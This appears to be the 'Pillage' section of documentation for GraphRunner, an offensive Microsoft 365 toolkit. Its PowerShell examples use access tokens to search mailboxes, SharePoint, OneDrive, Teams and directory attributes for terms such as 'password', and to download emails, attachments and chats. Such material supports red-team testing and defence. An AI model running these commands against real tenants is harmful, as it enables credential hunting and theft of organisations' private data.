# Pillage

#### Invoke-SearchMailbox
This module uses the Graph search API to search for specific terms in emails and allows the user to download them including attachments.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
SearchTerm     - The term you want to search for in the mailbox
MessageCount   - The amount of messages returned in the search results (default = 25)
OutFile        - File to output a list of emails to
PageResults    - Enables paging to page through results
```
```PowerShell
Invoke-SearchMailbox -Tokens $tokens -SearchTerm "password" -MessageCount 40
```

![Untitled](https://github.com/dafthack/GraphRunner/assets/2296229/91f8efaf-5bf4-45cd-98d2-2f8ca9081589)

![Untitled](https://github.com/dafthack/GraphRunner/assets/2296229/f3403a4a-838f-4078-acf0-8a527754bf75)


#### Invoke-SearchSharePointAndOneDrive
This module uses the Graph search API to search for specific terms in all SharePoint and OneDrive drives available to the logged in user. It prompts the user which files they want to download.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
SearchTerm     - The term you want to search for. This accepts KQL queries so you can use terms like "filetype", "content", and more.
ResultCount    - The amount of files returned in the search results (default = 25)
PageResults    - Using paging it will return all possible results for a search term
```
```PowerShell
Invoke-SearchSharePointAndOneDrive -Tokens $tokens -SearchTerm 'password AND filetype:xlsx'
```
![Untitled](https://github.com/dafthack/GraphRunner/assets/2296229/759a8b7d-3997-48b7-89af-19bf45550bac)

You can use this short script to loop through the default_detectors.json file (Snaffler-like functionality)
```PowerShell
$folderName = "SharePointSearch-" + (Get-Date -Format 'yyyyMMddHHmmss')
New-Item -Path $folderName -ItemType Directory | Out-Null
$spout = "$folderName\interesting-files.csv"
$DetectorFile = ".\default_detectors.json"
$detectors = Get-Content $DetectorFile
$detector = $detectors |ConvertFrom-Json
foreach($detect in $detector.Detectors){Invoke-SearchSharePointAndOneDrive  -Tokens $tokens -SearchTerm $detect.SearchQuery -DetectorName $detect.DetectorName -PageResults -ResultCount 500 -ReportOnly -OutFile $spout -GraphRun}
```

![Untitled](https://github.com/dafthack/GraphRunner/assets/2296229/ee0b2e6c-42e0-43eb-9570-c68c17a7ed26)


#### Invoke-ImmersiveFileReader
Simple module to read a file with the immersive reader.
```
--OPTIONS--
Tokens           - Pass the $tokens global variable after authenticating to this parameter
SharePointDomain - The target SharePoint domain. e.g. targetcompany.sharepoint.com
DriveID          - The drive ID
FileID           - The ID of the file to open
```
```PowerShell
Invoke-ImmersiveFileReader -Tokens $tokens -SharePointDomain targetcompany.sharepoint.com -DriveID <drive ID> -FileID <FileID>
```

#### Invoke-SearchTeams
This module uses the Substrate search API to search for specific terms in Teams channels visible to the logged in user.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
SearchTerm     - The term you want to search for in Teams messages
ResultSize     - The amount of messages returned in the search results (default = 50)
OutFile        - File to output the results of the search to
```
```PowerShell
Invoke-SearchTeams -Tokens $tokens -SearchTerm "password" -ResultSize 100
```

![Untitled](https://github.com/dafthack/GraphRunner/assets/2296229/236a9277-43a3-4e09-95e6-a9ff6b61140f)


#### Invoke-SearchUserAttributes
This module will query user attributes from the directory and search through them for a specific term.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
SearchTerm     - The term you want to search across user attributes
```
```PowerShell
Invoke-SearchUserAttributes -Tokens $tokens -SearchTerm "password"
```

![image](https://github.com/dafthack/GraphRunner/assets/2296229/0b1a0ed2-5108-4b98-8208-32abc440f049)


#### Get-Inbox
This module will pull the latest emails from the inbox of a particular user. NOTE: This is the module you want to use if you are reading mail from a shared mailbox.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
userid         - Email address of the mailbox you want to read
TotalMessages  - Default is 25, Max is 1000
OutFile        - File to output the results to
```
```PowerShell
Get-Inbox -Tokens $tokens -userid deckard@tyrellcorporation.io -TotalMessages 50 -OutFile emails.csv
```

![Untitled](https://github.com/dafthack/GraphRunner/assets/2296229/63438e06-b45e-4d9f-8e36-a6f8f3c825ea)


#### Get-TeamsChat
This module downloads full Teams chat conversations. It will prompt to either download all conversations for a particular user or if you want to download individual conversations using a chat ID. This modules requires that you have a token scoped to Chat.ReadBasic, Chat.Read, or Chat.ReadWrite.
```
--OPTIONS--
Tokens         - Pass the $tokens global variable after authenticating to this parameter
```
```PowerShell
Get-TeamsChat -Tokens $tokens 
```
![image](https://github.com/dafthack/GraphRunner/assets/2296229/3078d4dd-901c-46f5-b001-d880e3a6b220)

![image](https://github.com/dafthack/GraphRunner/assets/2296229/c0bcb471-3c49-47ff-b185-be6d56d2b437)

